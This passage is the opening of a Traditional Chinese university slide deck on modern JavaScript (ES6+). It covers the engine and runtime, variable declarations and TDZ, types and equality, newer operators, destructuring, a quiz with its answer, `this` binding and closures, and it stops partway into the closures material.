---
marp: true
theme: web-theme
_class: lead
paginate: true
html: true
header: '網頁程式設計 (Web) | Ch04 JavaScript'
footer: '[nlh·teach](https://nlhsueh.github.io/teach/) · [網頁程式設計 (Web)](../../index.html) <span class="footer-nav-group"><a class="footer-ch-nav" href="slide03t_css.html" title="上一章：Ch03 CSS3" aria-label="上一章：Ch03 CSS3">‹</a><a class="footer-ch-nav" href="slide05t_framework.html" title="下一章：Ch05 前端框架" aria-label="下一章：Ch05 前端框架">›</a></span>'
---

# Ch04 現代 JavaScript (ES6+)、DOM 操作與事件驅動介面
### Modern JavaScript (ES6+), DOM Manipulation & Event-Driven UI

薛念林 教授 (Professor Nien-Lin Hsueh)
逢甲大學資訊工程學系 · Department of Information Engineering and Computer Science, Feng Chia University

> 本章建立現代前端開發的核心工程能力：從 JavaScript 執行引擎、型別系統、閉包與原型出發，銜接不可變函數式管線、零 XSS 安全 DOM 渲染與事件委派架構，最終掌握 Event Loop、`Promise` / `async`、`fetch()` 逾時防禦與用戶端儲存。

<!--
本章為「網頁程式設計」課程第四章，銜接 Ch02 語意化 HTML5 與 Ch03 現代 CSS3 版面系統，完整展開兩週（4 至 6 小時）大學資訊工程深度講授。課程直接對齊 ECMAScript 2015 (ES6) 至 ES2024 標準與 WHATWG DOM / HTML Living Standard，捨棄已過時之 ES5 寫法，系統性涵蓋七大主題：執行環境與型別系統、函式閉包與原型物件、不可變資料管線與現代內建原語、防禦 DOM XSS 之安全節點操作、事件委派與節流效能控管、非同步 Event Loop 與具容錯能力之網路資料存取，以及整合實作 Lab 04 與跨章節銜接至 Ch05 前端框架。
-->

---
<!-- _class: outline-slide -->
<!-- header: '本章重點導讀' -->

## 本章重點導讀 (Chapter Outline)

<div class="card-deck">
<div class="two-columns">
<div class="card">

### 語言核心、物件模型與不可變資料

- [**4.1 執行環境、型別系統與 ES6+ 語法核心**](#3)：V8 引擎、`const`/`let`/TDZ、7 種基本型別、嚴格相等 `===`、`?.`/`??` 與解構展開
- [**4.2 函式、作用域、閉包、模組與原型物件**](#11)：箭頭函式詞彙 `this`、閉包環境捕獲、ES Modules、`class` 原型鏈、`Map`/`Set` 與錯誤鏈結
- [**4.3 函數式資料管線與現代內建原語**](#19)：`map`/`filter`/`reduce`、`.toSorted()`/`.with()`、`structuredClone()`、`Object.groupBy()`、`URLSearchParams` 與 `Intl`

</div>
<div class="card">

### 安全 DOM、事件架構、非同步與實作

- [**4.4 DOM 深入操作、安全渲染與樣式互動**](#26)：靜態 `NodeList`、`<template>`/`replaceChildren()`、DOM XSS 攻防模擬、CSS 變數橋接與 `<dialog>`
- [**4.5 事件驅動架構、表單處理與效能節流**](#34)：`AbortController`、三階段傳播模擬、`O(1)` 事件委派、`FormData`、`CustomEvent`、Debounce 與 Throttle
- [**4.6 非同步 JavaScript、Event Loop、Fetch 與儲存**](#42)：Microtask/Macrotask 步進模擬、`Promise` 組合器、`async`/`await` 並行、`AbortSignal.timeout()` 與儲存安全
- [**4.7 綜合演練、Lab 04 與參考解答**](#51)：程式碼審查挑戰、Study Sprint 實習預覽、AI 審查規範與 6 題 CCQ 解析

</div>
</div>
<div class="callout">
🎯 <strong>學習主軸（含 7 座互動實驗室 + 6 題 CCQ）：</strong>現代原生 JavaScript 工程的核心支柱是「<strong>不可變資料流 + 安全無 XSS 渲染 + 事件委派解耦 + 具逾時防護的非同步存取</strong>」。
</div>
</div>

<!--
本章 62 頁教材採取由語言底層向瀏覽器介面與網路並發層層遞進的架構。上半部（4.1 至 4.3 節）聚焦 ECMAScript 語言核心與記憶體模型，釐清執行期堆疊、暫時性死區、詞彙閉包圖解、原型鏈與現代無變異資料管線；下半部（4.4 至 4.6 節）深入瀏覽器宿主環境，透過七座內建互動模擬器（陣列管線、DOM 狀態同步、DOM XSS 攻防、事件傳播、Debounce/Throttle 時序、Event Loop 步進、非同步並發競速）將抽象執行期機制具象化，並於 4.7 節銜接 Lab 04 架構圖與下一章前端元件框架之設計動機。
-->

---
<!-- _class: lead -->
<!-- header: '4.1 執行環境、型別與 ES6+ 核心' -->

# 4.1 執行環境、型別系統與 ES6+ 語法核心
### Runtime Anatomy, Type System & Modern ES6+ Foundations

> 理解引擎如何配置記憶體與解析型別，才能寫出零隱含轉型臭蟲的現代 JavaScript。

<!--
本節為第四章第一單元（第 3 至 10 頁），從瀏覽器 JavaScript 引擎架構（Heap、Call Stack 與 Web APIs）切入，進而解析區塊作用域與暫時性死區 (TDZ)、7 種基本型別與參考型別之記憶體語意、寬鬆相等 == 導致之隱含強制轉型陷阱、ES2020 空值防禦運算子以及解構與展開運算語法，並以 CCQ 1 檢核核心觀念。
-->

---
<!-- header: '4.1 執行環境、型別與 ES6+ 核心' -->

## 4.1 JavaScript 引擎與瀏覽器執行環境解剖

<div class="card-deck">
<div class="two-columns-64">
<div class="card" style="padding:14px 16px;">

### 瀏覽器執行時期架構 (V8 / SpiderMonkey)

<div class="web-svg-box" style="padding:8px 10px;">
<svg viewBox="0 0 600 228" width="100%" role="img" aria-label="JavaScript 引擎與瀏覽器宿主環境架構圖：包含 Memory Heap、Call Stack、Web APIs 與 Callback Queues" style="max-height:232px;display:block;">
  <rect x="8" y="8" width="318" height="212" rx="10" fill="#f0fdfa" stroke="#0d9488" stroke-width="2"/>
  <text x="167" y="30" text-anchor="middle" font-size="14" font-weight="700" fill="#134e4a">JS Engine (V8 / SpiderMonkey / JSC)</text>
  <rect x="22" y="44" width="136" height="160" rx="8" fill="#ffffff" stroke="#0d9488" stroke-width="1.6"/>
  <text x="90" y="66" text-anchor="middle" font-size="13" font-weight="700" fill="#0f766e">Memory Heap</text>
  <rect x="34" y="80" width="112" height="30" rx="6" fill="#ccfbf1" stroke="#14b8a6"/>
  <text x="90" y="100" text-anchor="middle" font-size="11.5" fill="#134e4a">Objects / Arrays</text>
  <rect x="34" y="118" width="112" height="30" rx="6" fill="#ccfbf1" stroke="#14b8a6"/>
  <text x="90" y="138" text-anchor="middle" font-size="11.5" fill="#134e4a">Closures / Maps</text>
  <text x="90" y="182" text-anchor="middle" font-size="11" fill="#475569">動態配置 + GC 回收</text>
  <rect x="174" y="44" width="138" height="160" rx="8" fill="#ffffff" stroke="#0284c7" stroke-width="1.6"/>
  <text x="243" y="66" text-anchor="middle" font-size="13" font-weight="700" fill="#0369a1">Call Stack (LIFO)</text>
  <rect x="186" y="80" width="114" height="28" rx="5" fill="#e0f2fe" stroke="#0284c7"/>
  <text x="243" y="99" text-anchor="middle" font-size="11.5" font-weight="600" fill="#0c4a6e">formatTitle()</text>
  <rect x="186" y="114" width="114" height="28" rx="5" fill="#e0f2fe" stroke="#0284c7"/>
  <text x="243" y="133" text-anchor="middle" font-size="11.5" font-weight="600" fill="#0c4a6e">renderList()</text>
  <rect x="186" y="148" width="114" height="28" rx="5" fill="#bae6fd" stroke="#0284c7"/>
  <text x="243" y="167" text-anchor="middle" font-size="11.5" font-weight="700" fill="#0c4a6e">global / module</text>
  <text x="243" y="194" text-anchor="middle" font-size="11" fill="#475569">單執行緒執行堆疊</text>
  <rect x="358" y="8" width="234" height="112" rx="10" fill="#fffbeb" stroke="#d97706" stroke-width="2"/>
  <text x="475" y="30" text-anchor="middle" font-size="13.5" font-weight="700" fill="#92400e">Browser Web APIs (宿主環境)</text>
  <text x="475" y="54" text-anchor="middle" font-size="12" fill="#78350f">DOM Tree · fetch() · Timers</text>
  <text x="475" y="76" text-anchor="middle" font-size="12" fill="#78350f">localStorage · URL · Crypto</text>
  <text x="475" y="102" text-anchor="middle" font-size="11" fill="#b45309">非同步 I/O 由瀏覽器背景執行緒處理</text>
  <rect x="358" y="138" width="234" height="82" rx="10" fill="#f5f3ff" stroke="#7c3aed" stroke-width="2"/>
  <text x="475" y="160" text-anchor="middle" font-size="13" font-weight="700" fill="#5b21b6">Event Loop &amp; Task Queues</text>
  <text x="475" y="182" text-anchor="middle" font-size="11.5" fill="#6d28d9">Microtask (Promise) 優先清空</text>
  <text x="475" y="202" text-anchor="middle" font-size="11.5" fill="#b45309">Macrotask (Timer / UI Event)</text>
  <g stroke="#334155" stroke-width="2" fill="none" marker-end="none">
    <path d="M326 68 L356 68"/>
    <path d="M475 120 L475 136"/>
    <path d="M358 178 L326 178"/>
  </g>
</svg>
</div>

</div>
<div class="card">

### 腳本載入模式比較

| 標籤寫法 | 解析行為 | 作用域與模式 |
| :--- | :--- | :--- |
| `<script src="a.js">` | 阻塞 HTML 解析 ⚠️ | 共用全域 `window` |
| `<script defer ...>` | 並行下載、DOM 就緒後依序執行 | 共用全域 `window` |
| `<script async ...>` | 下載完立即中斷解析執行 | 順序不保證 |
| `<script type="module">` | **自動 `defer`**、解析完執行 ✅ | **獨立模組作用域 + Strict Mode** |

- **實務準則**：現代應用程式一律使用 `<script type="module" src="./app.js"></script>`，徹底杜絕全域變數汙染。

</div>
</div>
<div class="callout">
💡 <strong>語言與宿主分離：</strong>ECMAScript 標準僅定義語法與內建物件（<code>Array</code>、<code>Promise</code>、<code>Map</code>）；<code>document</code>、<code>fetch</code>、<code>setTimeout</code> 皆由瀏覽器 <strong>Web APIs</strong> 提供。
</div>
</div>

<!--
JavaScript 的執行環境由「語言引擎」與「宿主環境 (Host Environment)」共同構成。以 Chrome/Edge 的 V8 或 Firefox 的 SpiderMonkey 為例，引擎內部透過即時編譯管線（如 V8 的 Ignition 直譯器與 TurboFan 最佳化編譯器）執行程式，並維護兩塊核心記憶體區域：存放物件與閉包環境的 Memory Heap（由分代垃圾回收器管理），以及追蹤函式呼叫幀 (Execution Context Frame) 的單執行緒 Call Stack。瀏覽器作為宿主環境則額外提供 DOM、Fetch、Timers 與 Storage 等 Web APIs，並透過 Event Loop 將非同步回呼送回主執行緒。在載入策略上，HTML5 標準的 <script type="module"> 原生具備延後執行 (defer)、強制嚴格模式與獨立詞彙作用域三大優勢，是現代前端開發的首選入口。
-->

---
<!-- header: '4.1 執行環境、型別與 ES6+ 核心' -->

## 4.1 `const`、`let` 與舊式 `var`：區塊作用域與 TDZ

<div class="card-deck">
<div class="two-columns">
<div class="card">

### 三種宣告方式規格比較

| 比較構面 | `var` (舊式，禁用) | `let` | `const` (預設優先) |
| :--- | :---: | :---: | :---: |
| **作用域** | 函式作用域 | 區塊 `{ }` | 區塊 `{ }` |
| **提升行為** | 初始為 `undefined` | 暫時性死區 TDZ | 暫時性死區 TDZ |
| **重複宣告** | 允許（易誤覆蓋） | 拋出 `SyntaxError` | 拋出 `SyntaxError` |
| **重新指派** | 允許 | 允許 | 禁止（鎖定綁定） |
| **全域屬性** | 掛載於 `window` | 不掛載 `window` | 不掛載 `window` |

- **暫時性死區 (Temporal Dead Zone, TDZ)**：從區塊起始至宣告語句執行前，變數已建立綁定但尚未初始化，提前存取立即拋出 `ReferenceError`。

</div>
<div class="card">

### TDZ 與 `const` 綁定語意實例

```javascript
// 1. TDZ 提早暴露錯誤，避免讀到靜默 undefined
{
  // console.log(rate); // ❌ ReferenceError (處於 TDZ)
  const rate = 0.95;
}

// 2. const 鎖定的是「變數綁定」，不是物件內部屬性
const user = { name: 'Ada', score: 90 };
user.score = 95;       // ✅ 合法：修改堆記憶體中的物件內容
// user = {};          // ❌ TypeError：不可重新指派綁定

// 3. 若需淺層凍結物件屬性，可搭配 Object.freeze()
const CONFIG = Object.freeze({ timeoutMs: 4000 });
// CONFIG.timeoutMs = 1000; // Strict Mode 拋出 TypeError
```

</div>
</div>
<div class="callout">
💡 <strong>工程紀律：</strong>預設一律宣告 <code>const</code>，僅在確需重新指派（如迴圈計數器或狀態替換）時改用 <code>let</code>；現代程式碼全面禁用 <code>var</code>。
</div>
</div>

<!--
ES6 引入 let 與 const 徹底修正了 ES5 var 僅具函式作用域 (Function Scope) 與變數提升 (Hoisting) 導致的經典缺陷。在執行環境進入詞彙區塊 (Block) 的建立階段 (Creation Phase) 時，引擎其實同樣會為 let 與 const 建立識別字綁定，但刻意將其維持在未初始化狀態，這段從區塊開頭到實際宣告語句之間的區域即稱為暫時性死區 (Temporal Dead Zone, TDZ)。任何位於 TDZ 的讀取或賦值都會拋出 ReferenceError，防止程式帶著未預期之 undefined 繼續執行。此外須明確區分「綁定不可變」與「值不可變」：const 僅防止識別字指向新的參考位址，若要禁止屬性修改須仰賴 Object.freeze() 或不可變資料更新模式。
-->

---
<!-- header: '4.1 執行環境、型別與 ES6+ 核心' -->

## 4.1 動態型別系統：7 種基本型別 vs 物件參考

<div class="card-deck">
<div class="two-columns">
<div class="card">

### ECMAScript 7 種基本型別 (Primitives)

| 型別 | `typeof` 結果 | 特性與代表值 |
| :--- | :--- | :--- |
| `string` | `'string'` | UTF-16 不可變字元序列 `'Web'` |
| `number` | `'number'` | IEEE 754 雙精度浮點數（含 `NaN`, `Infinity`） |
| `bigint` | `'bigint'` | 任意精度整數 `9007199254740993n` |
| `boolean` | `'boolean'` | `true` / `false` |
| `undefined` | `'undefined'` | 已宣告但尚未賦值之預設狀態 |
| `symbol` | `'symbol'` | 唯一不衝突之鍵值 `Symbol('id')` |
| `null` | `'object'` ⚠️ | 明確表示「空值／無物件」 |

- 所有基本型別皆<strong>不可變 (Immutable)</strong>，賦值與傳參採<strong>依值複製</strong>。

</div>
<div class="card">

### 參考型別 (`Object`) 與型別檢測陷阱

```javascript
// 1. 歷史遺留臭蟲 (1995)：typeof null === 'object'
typeof null;              // 'object' ⚠️ 不可用 typeof 判 null!
const isNull = x === null;

// 2. 陣列也是物件，必須以 Array.isArray() 辨識
typeof [1, 2, 3];         // 'object'
Array.isArray([1, 2, 3]); // true ✅

// 3. 物件採「參考共享」：修改別名會影響原物件
const a = { count: 1 };
const b = a;
b.count = 2;
console.log(a.count);     // 2（a 與 b 指向同一塊 Heap 記憶體）

// 4. 浮點數精度陷阱 (IEEE 754)
0.1 + 0.2 === 0.3;        // false (0.30000000000000004)
```

</div>
</div>
<div class="callout">
⚠️ <strong>型別檢查守則：</strong>檢查 <code>null</code> 用 <code>x === null</code>、檢查陣列用 <code>Array.isArray(x)</code>、處理金融金額以整數「分」或 <code>BigInt</code> 計算避免浮點誤差。
</div>
</div>

<!--
JavaScript 是動態弱型別語言：變數本身不綁定型別，執行時期的值才攜帶型別資訊。ECMAScript 規格定義七種基本型別 (Primitives) 與一種複合型別 (Object，涵蓋純物件、Array、Function、Map、Set、Date 與 RegExp)。基本型別值不可變且依值傳遞，物件則儲存於 Heap 中並以參考位址傳遞。實務上有三個經典陷阱必須銘記：(1) 1995 年首版引擎將 null 的底層型別標籤誤編為全零（與物件相同），導致 typeof null 永遠回傳 'object' 且為維持網路相容性永不修正；(2) number 採用 IEEE 754 64-bit 浮點數，最大安全整數為 Number.MAX_SAFE_INTEGER (2 的 53 次方減 1)，超過精度須改用 ES2020 BigInt；(3) typeof 無法區分一般物件與陣列，必須使用 Array.isArray()。
-->

---
<!-- header: '4.1 執行環境、型別與 ES6+ 核心' -->

## 4.1 隱含轉型、Truthy/Falsy 與嚴格相等 (`===`)

<div class="card-deck">
<div class="two-columns">
<div class="card">

### 僅有的 8 個 Falsy 值（其餘全為 Truthy！）

- **8 個 Falsy 值**：`false`、`0`、`-0`、`0n`、`""`（空字串）、`null`、`undefined`、`NaN`。
- **常見誤判（皆為 Truthy ✅）**：
  - 空陣列 `[]`、空物件 `{}`
  - 字串 `"0"`、字串 `"false"`、空白字串 `" "`

```javascript
// ⚠️ 寬鬆相等 == 的隱含強制轉型災難
0 == false;        // true  (布林轉數字 0)
'' == 0;           // true  (空字串轉數字 0)
'0' == false;      // true  (兩側皆轉為數字 0)
[] == ![];         // true  (空陣列轉 '' 再轉 0!)
null == undefined; // true  (規格特例)
```

</div>
<div class="card">

### 嚴格相等 `===`、`Object.is()` 與 `Number.isNaN()`

```javascript
// ✅ 嚴格相等 ===：型別不同立即回傳 false，絕不轉型
0 === false;             // false
'' === 0;                // false
null === undefined;      // false

// ⚠️ NaN 不等於任何值（包含它自己）
NaN === NaN;             // false
isNaN('hello');          // true  ⚠️ 全域 isNaN 會先轉數字!
Number.isNaN('hello');   // false ✅ 不轉型，精準判斷 NaN
Number.isNaN(NaN);       // true  ✅

// ✅ Object.is()：SameValue 演算法（React 狀態比對底層）
Object.is(NaN, NaN);     // true
Object.is(+0, -0);       // false（=== 視為 true）
```

</div>
</div>
<div class="callout">
🛡️ <strong>比對黃金法則：</strong>全專案一律使用 <code>===</code> 與 <code>!==</code>；檢測無效數值一律呼叫 <code>Number.isNaN()</code>，需要區分 <code>NaN</code> 或正負零時使用 <code>Object.is()</code>。
</div>
</div>

<!--
JavaScript 的抽象相等比較演算法 (Abstract Equality Comparison, ==) 在兩側操作數型別不同時會依序觸發 ToNumber 與 ToPrimitive 隱含強制轉型，不僅違反直覺，更不具備傳遞性（例如 '0' == 0 與 0 == '' 皆為真，但 '0' == '' 為假）。因此現代工程規範全面禁止 ==，強制採用嚴格相等 ===。同時須注意全域函式 isNaN(x) 會先執行 Number(x) 強制轉型，導致 isNaN('abc') 誤回傳 true，應全面改用 ES6 的 Number.isNaN(x)。最後，ES6 提供的 Object.is() 實作了規格中的 SameValue 演算法，修正了 === 中 NaN !== NaN 與 +0 === -0 兩項 IEEE 754 邊界行為，也是現代前端框架偵測狀態變更的基礎。
-->

---
<!-- header: '4.1 執行環境、型別與 ES6+ 核心' -->

## 4.1 現代運算子：樣板字串、`?.`、`??` 與邏輯指派

<div class="card-deck">
<div class="two-columns">
<div class="card">

### 樣板字串、可選串連 (`?.`) 與空值合併 (`??`)

```javascript
const user = { profile: { name: 'Ada' }, retries: 0, note: '' };

// 1. 樣板字串：支援多行字串與任意表達式插值
const msg = `Hi ${user.profile.name}, left: ${3 - user.retries}`;

// 2. 可選串連 (?.)：遇 null/undefined 短路回傳 undefined
const city = user.address?.city;     // undefined（不拋錯）
const firstTag = user.tags?.[0];     // 安全存取陣列索引
const result = user.onSave?.();      // 安全呼叫可選回呼函式

// 3. 空值合併 (??) vs 邏輯或 (||)：避開 0 與 '' 臭蟲！
const r1 = user.retries || 3;        // 3 ⚠️ 誤把合法 0 覆蓋！
const r2 = user.retries ?? 3;        // 0 ✅ 僅對 null/undefined 生效
const n2 = user.note ?? '無備註';    // '' ✅ 保留合法空字串
```

</div>
<div class="card">

### ES2021 邏輯指派運算子 (`??=`, `||=`, `&&=`)

| 運算子 | 等價寫法（具短路特性） | 典型實務場景 |
| :--- | :--- | :--- |
| `a ??= b` | `a ?? (a = b)` | 補上 `null`/`undefined` 預設設定 |
| `a ||= b` | `a \|\| (a = b)` | 補上空字串或 falsy 預設值 |
| `a &&= b` | `a && (a = b)` | 僅當物件存在時進行轉換更新 |

```javascript
function normalizeOptions(opts) {
  opts.timeout ??= 4000;    // 若為 0 保留，僅 null/undefined 補值
  opts.label ||= 'Default'; // 若為 '' 則改為 'Default'
  opts.tag &&= opts.tag.trim(); // 有值才修剪空白
  return opts;
}
```

</div>
</div>
<div class="callout">
⚠️ <strong>高頻考點：</strong>只要欄位合法值包含 <code>0</code>、<code>false</code> 或空字串 <code>''</code>（如頁碼、折扣、分數、重試次數），一律使用 <code>??</code> 與 <code>??=</code>，嚴禁使用 <code>||</code>。
</div>
</div>

<!--
ES2020 的 Optional Chaining (?.) 與 Nullish Coalescing (??) 徹底消除了過去深層屬性存取必須撰寫的冗長防禦鏈（例如 a && a.b && a.b.c）。?. 支援屬性存取 (?.)、動態索引 (?.[]) 與函式呼叫 (?.()) 三種形式，遇見 null 或 undefined 立即短路且不求值右側表達式。?? 則專精於區分「缺值 (null/undefined)」與「有意義之假值 (0, '', false)」，修復前端表單與設定檔長期以來誤用 || 覆寫數值 0 的經典錯誤。ES2021 進一步引入邏輯指派運算子 (??=, ||=, &&=)，具備短路特性：若左側條件已滿足，甚至不會觸發右側的 setter 或重新賦值動作。
-->

---
<!-- header: '4.1 執行環境、型別與 ES6+ 核心' -->

## 4.1 解構賦值 (Destructuring)、展開 (`...`) 與其餘參數

<div class="card-deck">
<div class="two-columns">
<div class="card">

### 物件與陣列解構（含重新命名與預設值）

```javascript
const task = {
  id: 't-101',
  title: 'ES6 Refactor',
  meta: { priority: 5 },
};

// 1. 物件解構：別名重新命名 + 預設值 + 巢狀擷取
const {
  title: taskName,
  status = 'todo',
  meta: { priority } = {},
} = task;

// 2. 陣列解構：首項提取、略過元素與原地交換
const [first, , third = 'none'] = ['es6', 'dom'];
let left = 1, right = 2;
[left, right] = [right, left]; // 零暫存變數交換
```

</div>
<div class="card">

### 展開運算 (`Spread`) 與其餘參數 (`Rest`)

```javascript
// 1. Spread 展開：淺拷貝並不可變覆寫物件／合併陣列
const nextTask = { ...task, status: 'done' };
const allTopics = ['html', ...['css', 'js'], 'react'];

// 2. Rest 其餘屬性：剔除特定欄位（不變異原物件）
const { id, ...payloadWithoutId } = task;

// 3. Rest 其餘參數：真正的 Array（取代舊式 arguments）
function sumScores(bonus, ...scores) {
  return bonus + scores.reduce((acc, s) => acc + s, 0);
}
sumScores(5, 80, 90, 85); // 260
```

- **陷阱提醒**：`{ ...task }` 僅執行<strong>淺拷貝 (Shallow Copy)</strong>，`nextTask.meta === task.meta` 仍共享同一巢狀參考！

</div>
</div>
<div class="callout">
💡 <strong>函式參數最佳實踐：</strong>參數超過 2 個時，改接收單一設定物件並於簽章處解構：<code>function createTask({ title, priority = 3 } = {})</code>，免記參數順序。
</div>
</div>

<!--
解構賦值 (Destructuring Assignment) 與展開／其餘語法 (Spread/Rest Syntax) 是現代 JavaScript 表達力的核心支柱。物件解構依屬性名稱對應，允許在取值當下重新命名（title: taskName）並指定預設值（僅於值為 undefined 時生效，對 null 不觸發預設值）；陣列解構則依可迭代協定 (Iterable Protocol) 順序取值。Spread 語法（...）常用於 React、Vue 與原生狀態管理中的單層不可變更新，但務必理解其僅複製第一層屬性，深層巢狀物件仍共用參考位址，需要深拷貝時應呼叫 structuredClone()。Rest 參數則永遠蒐集為真正的 Array 實例，並支援所有陣列高階方法，全面取代舊式無法在箭頭函式使用之 arguments 類陣列物件。
-->

---
<!-- header: '4.1 執行環境、型別與 ES6+ 核心' -->

## 概念核對問答 (CCQ 1)

<div class="ccq-columns">
<div class="ccq-text">

檢視下方 ES6+ 程式碼片段，關於各行求值結果與執行期行為之敘述，何者<strong>正確</strong>？

```javascript
const cfg = { retries: 0, label: '' };
const a = cfg.retries || 3;
const b = cfg.retries ?? 3;
const c = typeof null === 'object';
const d = (0 == false) && (0 === false);
console.log(a, b, c, d);
```

- **A.** 輸出 `0 0 false false`，因為 `||` 與 `??` 皆保留 `0`，且 `typeof null` 回傳 `'null'`。
- **B.** 輸出 `3 0 false true`，因為 `typeof null` 回傳 `'null'`，且 `0 === false` 成立。
- **C.** 輸出 `3 0 true false`，因為 `||` 將 `0` 視為 falsy、`??` 保留 `0`、`typeof null` 為 `'object'` 且 `===` 拒絕跨型別相等。
- **D.** 執行時拋出 `ReferenceError`，因為以 `const` 宣告的 `cfg` 不可透過屬性存取運算子讀取欄位。

</div>
<div class="ccq-logo">
<div class="ccq-badge-card">
<div class="ccq-badge-icon">🧠</div>
<strong>CCQ 1</strong><br>
<code>||</code> vs <code>??</code><br>
<code>typeof null</code><br>
嚴格相等 <code>===</code>
</div>
</div>
</div>

<!--
本題整合評量 4.1 節四項最容易在實務引發臭蟲的語言核心語意：(1) cfg.retries 為數值 0，邏輯或 || 將 0 視為 falsy 而退回預設值 3，故 a === 3；(2) 空值合併 ?? 僅在左側為 null 或 undefined 時才套用右側預設值，故 b === 0；(3) 受限於歷史相容性，typeof null 永遠回傳字串 'object'，故 c === true；(4) 0 == false 因隱含強制轉型為 true，但嚴格相等 0 === false 因型別不同為 false，兩者邏輯且結果 d === false。綜合四項輸出為 3 0 true false，正確答案為 C。
-->

---
<!-- _class: lead -->
<!-- header: '4.2 函式、閉包、模組與原型物件' -->

# 4.2 函式、作用域、閉包、模組與原型物件
### Functions, Lexical Closures, ES Modules, Prototypes & Collections

> 掌握一級函式、閉包封裝、靜態模組與原型委派，是駕馭大型前端架構與除錯的基石。

<!--
本節為第四章第二單元（第 11 至 18 頁），深入探討 JavaScript 作為多典範語言的核心機制：函式宣告與箭頭函式詞彙 this 之差異、詞彙作用域與閉包記憶體保存原理、原生 ES Modules 靜態依賴分析、原型鏈委派與現代 class 私有欄位、ES6 Map 與 Set 集合結構，以及防禦性自訂錯誤與 Error Cause 鏈結，並以 CCQ 2 檢核理解。
-->

---
<!-- header: '4.2 函式、閉包、模組與原型物件' -->

## 4.2 函式深入剖析：宣告、表達式、箭頭函式與 `this`

<div class="card-deck">
<div class="two-columns">
<div class="card">

### 三種函式定義與特性比較

| 形式 | 提升 (Hoisting) | 自身 `this` | 可作建構子 `new` |
| :--- | :---: | :---: | :---: |
| `function f() {}` | 完整提升 | 動態綁定（呼叫端） | ✅ 可以 |
| `const f = function() {}` | 處於 TDZ | 動態綁定（呼叫端） | ✅ 可以 |
| `const f = () => {}` | 處於 TDZ | **詞彙綁定（外層）** | ❌ 不可 |

- **預設參數 (Default Params)**：僅當實參為 `undefined` 時求值，支援參考前方參數，例如 `function pad(str, len = str.length + 2)`。
- **一級函式 (First-Class)**：函式即物件，可存於變數、當參數傳入（回呼）或由函式回傳（工廠）。

</div>
<div class="card">

### 詞彙 `this` vs 動態 `this` 實戰對比

```javascript
class Timer {
  constructor() { this.seconds = 0; }
  start() {
    // ✅ 箭頭函式繼承外層 start() 的詞彙 this
    setInterval(() => { this.seconds += 1; }, 1000);
  }
}

// ⚠️ 反例：物件方法寫成箭頭函式會遺失 this
const counter = {
  count: 0,
  badInc: () => { this.count += 1; }, // undefined!
  inc() { this.count += 1; },         // ✅ 綁定 counter
};
const makeTask = (id) => ({ id, done: false });
```

</div>
</div>
<div class="callout">
🎯 <strong>選用口訣：</strong>回呼函式（<code>map</code>、<code>setTimeout</code>、事件內層）優先用<strong>箭頭函式</strong>保留外層 <code>this</code>；物件方法與需要 <code>this</code> 動態指涉呼叫端時使用標準方法語法。
</div>
</div>

<!--
JavaScript 函式的 this 綁定規則是初學者最常混淆的主題。傳統 function 採用動態綁定 (Dynamic Binding)，其 this 並非在撰寫時決定，而是由呼叫當下的方式決定（依序為 new 建構子、call/apply/bind 顯式綁定、物件方法隱式綁定、以及嚴格模式下為 undefined 的預設綁定）。箭頭函式 (Arrow Function) 本身不建立獨立的 this 與 arguments 綁定，而是沿詞彙作用域鏈向上查找外層環境的 this (Lexical this)，因此非常適合非同步回呼與陣列高階方法，但不可用於需要動態 this 的物件方法或建構函式。
-->

---
<!-- header: '4.2 函式、閉包、模組與原型物件' -->

## 4.2 詞彙作用域與閉包 (Closures)：狀態封裝與迴圈陷阱

<div class="card-deck">
<div class="two-columns">
<div class="card" style="padding:14px 16px;">

### 閉包記憶體保存示意圖

<div class="web-svg-box" style="padding:8px;">
<svg viewBox="0 0 470 175" width="100%" role="img" aria-label="閉包詞彙環境捕獲示意圖：內層函式透過 [[Environment]] 保留外層 count 變數" style="max-height:175px;display:block;">
  <rect x="10" y="12" width="215" height="150" rx="10" fill="#f0fdfa" stroke="#0d9488" stroke-width="2"/>
  <text x="117" y="34" text-anchor="middle" font-size="13" font-weight="700" fill="#134e4a">Outer Lexical Env (Heap)</text>
  <rect x="26" y="48" width="183" height="44" rx="7" fill="#ffffff" stroke="#14b8a6" stroke-width="1.5"/>
  <text x="117" y="68" text-anchor="middle" font-size="12.5" font-weight="700" fill="#0f766e">let count = 0</text>
  <text x="117" y="84" text-anchor="middle" font-size="11" fill="#475569">私有狀態（外部無法直接存取）</text>
  <text x="117" y="120" text-anchor="middle" font-size="11.5" fill="#0f766e">createCounter() 已從</text>
  <text x="117" y="138" text-anchor="middle" font-size="11.5" fill="#0f766e">Call Stack 彈出，但未遭 GC！</text>
  <rect x="265" y="32" width="195" height="110" rx="10" fill="#eff6ff" stroke="#0284c7" stroke-width="2"/>
  <text x="362" y="56" text-anchor="middle" font-size="13" font-weight="700" fill="#0c4a6e">Returned Closure fn</text>
  <text x="362" y="80" text-anchor="middle" font-size="12" fill="#1e293b">() =&gt; ++count</text>
  <rect x="281" y="94" width="163" height="34" rx="6" fill="#dbeafe" stroke="#2563eb"/>
  <text x="362" y="115" text-anchor="middle" font-size="11.5" font-weight="700" fill="#1e40af">[[Environment]] 參考指標</text>
  <path d="M281 111 C250 111 248 70 212 70" stroke="#2563eb" stroke-width="2.2" fill="none"/>
  <polygon points="210,70 218,65 218,75" fill="#2563eb"/>
</svg>
</div>

- **閉包定義**：函式與其定義當下所處之<strong>詞彙環境 (Lexical Environment)</strong> 的組合，使內層函式在外層返回後仍可讀寫該外部變數。

</div>
<div class="card">

### 私有計數器工廠與經典 `for` 迴圈陷阱

```javascript
// 1. 閉包實作私有狀態封裝（每次呼叫建立獨立環境）
function createCounter(start = 0) {
  let count = start;
  return () => ++count;
}
const c1 = createCounter();
c1(); // 1
c1(); // 2 （另一實例 createCounter() 仍從 1 起算）

// 2. 經典面試陷阱：var 共享同一變數 vs let 每次迭代獨立綁定
for (var i = 0; i < 3; i++) {
  setTimeout(() => console.log('var:', i), 0); // 印出 3, 3, 3 ❌
}
for (let j = 0; j < 3; j++) {
  setTimeout(() => console.log('let:', j), 0); // 印出 0, 1, 2 ✅
}
```

</div>
</div>
<div class="callout">
💡 <strong>實務應用：</strong>閉包是 <code>debounce</code>／<code>throttle</code>、私有模組狀態、偏函式套用 (Partial Application) 以及 React Hooks 底層記憶狀態的核心原理。
</div>
</div>

<!--
